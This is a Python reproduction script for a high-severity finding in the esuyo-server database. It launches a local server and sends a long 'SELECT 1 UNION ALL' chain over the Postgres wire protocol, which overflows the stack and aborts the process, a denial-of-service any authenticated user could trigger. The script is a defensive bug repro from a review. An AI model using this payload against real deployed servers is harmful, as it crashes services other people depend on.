#!/usr/bin/env python3
"""Minimal repro for HIGH-1 (stack-overflow abort on UNION ALL chain).

Starts the release esuyo-server (trust auth, :memory:) per size and
sends `SELECT 1 UNION ALL SELECT 1 ...` as a simple Query. Observed on
the 10efce0 release build (bench, 2026-12-16): N=1000 aborts the
process (SIGABRT, "thread 'tokio-rt-worker' has overflowed its stack")
deterministically (2/2 runs); N=100/300/500/800/2000 survived in those
runs. Stack-overflow thresholds are environment/thread-stack
dependent — treat ~1000-term chains as the dangerous class, not a
magic constant. Any authenticated PG user can send this; trust mode
is used here only to keep the repro minimal.

Usage: ESUYO_SERVER_BIN=/path/to/esuyo-server python3 repro_union_crash.py
"""
import os
import socket
import struct
import subprocess
import time

BIN = os.environ.get("ESUYO_SERVER_BIN",
                     os.path.expanduser("~/bench/wt-review-wirefuzz/target/release/esuyo-server"))
PORT = 19248


def cstr(s):
    return s.encode() + b"\x00"


def frame(t, p):
    return t.encode() + struct.pack(">i", len(p) + 4) + p


def startup():
    body = (struct.pack(">i", 196608) + cstr("user") + cstr("esuyo") +
            cstr("database") + cstr("postgres") + b"\x00")
    return struct.pack(">i", len(body) + 4) + body


def health():
    try:
        s = socket.create_connection(("127.0.0.1", PORT), timeout=3)
        s.sendall(startup())
        s.settimeout(3)
        s.recv(65536)
        s.sendall(frame("Q", cstr("SELECT 1")))
        data = s.recv(65536)
        s.close()
        return len(data) > 0
    except OSError:
        return False


for n in [100, 300, 500, 800, 1000, 2000]:
    proc = subprocess.Popen([BIN, "--data-dir", ":memory:", "--listen", f"127.0.0.1:{PORT}",
                             "--auth", "trust"],
                            stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    time.sleep(1.5)
    alive0 = health()
    sql = " UNION ALL ".join(["SELECT 1"] * n)
    try:
        s = socket.create_connection(("127.0.0.1", PORT), timeout=5)
        s.sendall(startup())
        s.settimeout(5)
        s.recv(65536)
        s.sendall(frame("Q", cstr(sql)))
        try:
            while True:
                if not s.recv(65536):
                    break
        except OSError:
            pass
        s.close()
    except OSError:
        pass
    time.sleep(0.5)
    rc = proc.poll()
    alive1 = health() if rc is None else False
    print(f"N={n} before={alive0} server_exit={rc} after_health={alive1}", flush=True)
    if rc is None:
        proc.kill()
    out = proc.communicate(timeout=5)[0].decode("utf-8", "replace")
    for line in out.splitlines():
        if "overflow" in line or "panic" in line or "abort" in line:
            print(f"  N={n} LOG: {line}", flush=True)
print("REPRO_DONE")
